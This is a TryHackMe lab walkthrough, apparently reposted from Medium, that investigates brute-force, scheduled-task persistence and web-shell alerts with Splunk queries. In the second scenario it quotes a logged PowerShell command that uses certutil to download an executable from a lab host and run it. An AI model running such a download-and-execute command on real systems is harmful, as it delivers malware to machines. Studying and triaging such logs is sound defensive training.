
# Alert Triage With Splunk | TryHackMe | Walkthrough

Hello everybody. today in this walkthrough i will go with you step by step in the investigation process of 3 scenarios provided in this lab.

in this lab we will use splunk. so I suppose you know the basics of it and the basic query syntax and some good knowledge of logs like windows logs, Sysmon and web access logs. so lets get started!.

My goal here is to keep things as simple and practical as possible. Since we don’t know the exact field names or how the data is parsed in the logs, I’ll focus more on the investigation logic rather than the tool itself.

Remember, what we can do here in Splunk can be achieved in any other SIEM solution — it’s all about the idea and the thought process behind the investigation.
<img width="1100" height="530" alt="image" src="https://github.com/user-attachments/assets/498e202f-da5a-4e58-b521-9cd97f8d4edb" />
## First Scenario: Initial Access Alert

### Alert details:

You’ve just started your first shift as a SOC analyst at an MSSP. Only a few minutes have passed since an alert about a possible brute force attack appeared on the platform.

### Alert Details:

- Alert Name: Brute Force Activity Detection
- Time: 17/09/2025 9:00:21 AM
- Target Host: tryhackme-2404
- Source IP: 10.10.242.248

Your job is to investigate this activity and decide whether it should be considered suspicious.

### Q: How many failed login attempts were made on the user john.smith?

here we need to check all events related to the source IP 10.10.242.248

when we search using it we found only auth.log events found only. so lets check what happened

when we give the action field a look we find many failure events observed so lets select it to narrow down our search

<img width="1100" height="490" alt="image" src="https://github.com/user-attachments/assets/e84cbca5-05e4-452e-8856-5f2a328f0ecc" />

now we find 631 log. we need to make it in a table to make our result looks better and easy to extract needed info and the count of each user failed login. i used the query:

```spl
src_ip=10.10.242.248 action=failure
| stats count by user
```
<img width="1100" height="277" alt="image" src="https://github.com/user-attachments/assets/c7e42639-3467-4ba8-bc8b-1fe4dd8fef0e" />

which shows us that the total failed logins on the user john.smith is 500

### What was the duration of the brute force attack in minutes?

ok now we need to make the results in table to include the time

so I used the query:

```spl
src_ip=10.10.242.248 action=failure
| table _time, user
```
<img width="1100" height="443" alt="image" src="https://github.com/user-attachments/assets/7c49707b-0267-4688-a148-0aecf4625cd1" />

now we have the first result time 2025–09–17 09:05:13.878

to save us some time I will reverse the results and get the other time

```spl
src_ip=10.10.242.248 action=failure
| reverse
| table _time, user
```

the first result we got after reversing the results is:

2025–09–17 09:00:21.045

making our answer is 5 minutes

### What username was the attacker able to privilege escalate to?

ok now when we go back one step and remove the action=failure and see the action=success

we found 3 logs for the IP having successful login on the user john.smith and no other user found.

Note the first login on the user after the brute force from the source IP was at the time 9:06:01.591 AM. lets keep it in mind in case we needed this info later.

lets check with the IP only if we can found any another type of logs other than the logins. “we can’t find”

ok let’s try to check all logs related to the user john.smith and exclude the action failure to filter the brute force logs

```spl
john.smith action!=failure
```

we have not 14 logs. lets check them carefully

we can found that interesting log which indicate that a session opened for the user root by john smith at the time 9:11 am

<img width="1100" height="68" alt="image" src="https://github.com/user-attachments/assets/7dd8c9d1-fcb7-4284-b34a-1cedfded73fb" />

making root our answer

### What is the name of the user account created by the attacker for persistence?

ok now when we checked another logs from the previous query results and we didn’t find anything related to user creation. so I guess it’s created with the root user for sure.

so lets filter logs with our host name and root simply:

```spl
tryhackme-2404 root
```

and we have 25 events. lets check if we can spot anything related to user addition

and yes we can find this:

<img width="1100" height="62" alt="image" src="https://github.com/user-attachments/assets/02ac2fb5-61a8-4a62-bc94-2395512342f8" />

which simply creates a user with the name system-utm

thats is our first scenario lets jump to the second!

---

## Second scenario: Persistence Alert

You are working as a Level 1 SOC Analyst on shift at an MSSP. An alert has come through indicating that a suspicious scheduled task was created on a host.

### Alert Details:

- Alert Name: Potential Task Scheduler Persistence Identified
- Time: 30/08/2025 10:06:07 AM
- Host: WIN-H015
- User: oliver.thompson
- Task Name: AssessmentTaskOne

Your job is to investigate this activity and decide whether it should be considered suspicious.

ok this alert indicates that there is a new schedule task created in the device WIN-H015 with the user oliver.thompson under that name AssessmentTaskOne

lets simply filter using those 3 strings

and we got 2 events. lets give them a look

the first event is the the event code 4698 which is for a schedule task creation. the second one with the event code 1. which is process creation event in sysmon.

anyway lets check the one with the event id 4698 as it will show us detailed info about the schedule task and what does it execute

<img width="1100" height="451" alt="image" src="https://github.com/user-attachments/assets/0c7a3ebd-604d-476f-8201-ac53c7d22730" />

anyway lets check the one with the event id 4698 as it will show us detailed info about the schedule task and what does it execute

```xml
<Exec>
<Command>powershell.exe</Command>
<Arguments>-Command “certutil.exe -urlcache -f http://tryhotme:9876/rv.exe C:\Users\OLIVER~1.THO\AppData\Local\Temp\3\DataCollector.exe; Start-Process C:\Users\OLIVER~1.THO\AppData\Local\Temp\3\DataCollector.exe”</Arguments>
</Exec>
```

which says it will execute powershell and will us certutil.exe to connect to the server http://tryhotme on port 9876 to download rv.exe

and will save it under the temp folder under another name “DataCollector.exe”.

this is certainly malicious!

anyway. lets check what the questions here are:

### What is the ProcessId of the process that created this malicious task?

ok lets go to the event with the event ID 1 “sysmon process creation” as it will has this detail for sure

<img width="1100" height="510" alt="image" src="https://github.com/user-attachments/assets/51ff442a-5324-4cb2-a566-7e28fc4841f2" />

and here it is:

ProcessId: 5816

### What is the name of the parent process for the process that created this malicious task?

lets check that same log for that info as well.

Join at 30% off

and we can find that the parent commandline is: “C:\Windows\system32\cmd.exe”

making our answer: cmd.exe

### Which local group did the attacker enumerate during discovery?

in such cases in windows when the attacker wants to enumerate users and groups he will use mostly net.exe or net1.exe

so lets first filter using the host name and net.exe and see the results:

```spl
WIN-H015 net.exe
```
<img width="1100" height="339" alt="image" src="https://github.com/user-attachments/assets/9779af5a-f144-47ec-a6ce-c8f494c463d4" />

and we can see the answer that the user used the command:

```cmd
net localgroup Administrators
```

### What is the name of the workstation from which the Threat Actor logged into this host?

ok here we need to filter with the host name we have WIN-H015 and the user we found enumerating oliver.thompson

honestly I don’t know how data is parsed using what names here but I guess we need to find remote logins “windows login type 10 or 3” on the device on that user. so let’s work to do this

used that query first to check if I can find anything useful here:

```spl
WIN-H015 oliver.thompson action=success logon
```

after looking around found that log with this quote:

> The New Logon fields indicate the account for whom the new logon was created, i.e. the account that was logged on.
>
> The network fields indicate where a remote logon request originated. Workstation name is not always available and may be left blank in some cases.

<img width="1100" height="162" alt="image" src="https://github.com/user-attachments/assets/2878a7b4-b4c2-48c1-a82e-a48602d0ec50" />

lets open that log and check all details

- we found here that the source IP is 10.10.157.155
- DEV-QA-SERVER

<img width="1100" height="514" alt="image" src="https://github.com/user-attachments/assets/9b1f2fdd-28d0-4a04-9871-4f3e0b851c45" />

making it our answer

to make sure of the answer and be sort of confident of it. when we review the net command enumerated the admin group we found it took place at 9:53 am. and the login was at 9:50 am. which makes sense

Lets go the the 3rd scenario:

---

## 3rd scenario: Possible Web Shell Alert

Your shift as an L1 SOC analyst continues, and you’ve now received the next alert that needs to be investigated. This time, the activity is related to the web.

### Alert Details:

- Alert Name: Potential Web Shell Upload Detected
- Time: 14/09/2025 09:31:51 AM
- Resource: http://web.trywinme.thm
- Suspicious IP: 171.251.232.40

Your job is to investigate this activity and decide whether it should be considered suspicious.

ok in the investigation part provided in try hack me. they discovered that the source IP is highly reported in abuse IP db.

lets discover logs related to the source IP to see what was happening before we proceed to the questions:

so as usual we gonna type the IP and hit the search button to see all related logs. and also to know how the fields are named.

<img width="1100" height="440" alt="image" src="https://github.com/user-attachments/assets/4f62074b-8dde-4a96-aca9-67d8ce99727f" />

good. we now see the web requests related here. we need to make a table to make our results more useful and structured. we will use the fileds:

- req_time
- clientip
- uri
- uri_path
- method
- status
- useragent

I guess those filed will be enough for now.

query used:

```spl
171.251.232.40
| table req_time, clientip, uri, uri_path, method, status, useragent
```
<img width="1100" height="435" alt="image" src="https://github.com/user-attachments/assets/f9f7c413-716a-4d5a-822a-5c21f7e69904" />

ok good. now the first clue we have from the table that the user agent here is Mozilla/5.0 (Hydra). and the uri /wp-login.php and there is multiple requests to it. which indicates the attacker uses hydra to brute force the login page.

lets exclude uri /wp-login.php to check if there is anything else.

```spl
171.251.232.40 uri !=”/wp-login.php”
| table req_time, clientip, uri, uri_path, method, status, useragent
```

we see there is 20 requests. some of them with 404 and other with 200s. but whats intersting that I found the user managed to access the /wp-admin/ page indicating that the brute force were successful and he managed to access the admin’s dashboard as shown.

<img width="1100" height="55" alt="image" src="https://github.com/user-attachments/assets/341d13a3-92c1-4a19-b568-d33fe65d83ac" />


the other interesting thing that uri found also:

<img width="1100" height="47" alt="image" src="https://github.com/user-attachments/assets/a90613a2-293e-4ebd-be9d-1beabdde2924" />


he requests some file=b374k.php. which i find suspicious and the-possible webshell-.

anyway I can’t find anything else interesting. so lets jump to the questions.

### Next Investigation Steps

These questions should be reviewed by the SOC Level 2 analyst:

- Was the brute force attack using Hydra successful?
- How did the attacker upload the web shell to the server, given that SOC L1 did not identify any traces of the upload?
- What specific actions did the attacker perform on the server using commands through the web shell?

### Questions:

#### What time did the brute-force activity using Hydra begin?

Answer Format Example: 2025–01–15 12:30:45

ok here we go to our first query. we will just add hydra user agent in our query to be more specific

```spl
171.251.232.40 useragent = “Mozilla/5.0 (Hydra)”
| table req_time, clientip, uri, uri_path, method, status, useragent
```

we click on the up button to sort in ascending order and we can find the start time was:

14/Sep/2025:21:20:27 +0000

Note: answer with the required format asked in the question.

#### Which user agent did the attacker use when interacting with the web shell?

ok we could identify the suspected webshell. lets take a step back and check which user agent used then.

which was:

```text
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/138.0.0.0 Safari/537.36
```

#### What was the number of requests made by the attacker to the server via the web shell?

ok we knew that the web shell file name was b374k.php. in this question I believe we need to check the requests with the b374k.php in referer. so lets search with it

<img width="1100" height="413" alt="image" src="https://github.com/user-attachments/assets/33ef7278-b11a-45bc-9ab6-bd0ee1e84233" />

and we can find 4 results.

---

## Original Source

https://medium.com/@body5401/thm-alert-triage-with-splunk-2baa7a17783c

## Attribution

A huge credit to Abdulla Abdulrhem for creating the
original documentation featured in this repository!

I have completed this learning path myself and am
sharing these materials here as evidence of my course
completion and to track my personal learning journey.

and thats it. I hope you found this walkthrough useful. have a good day!
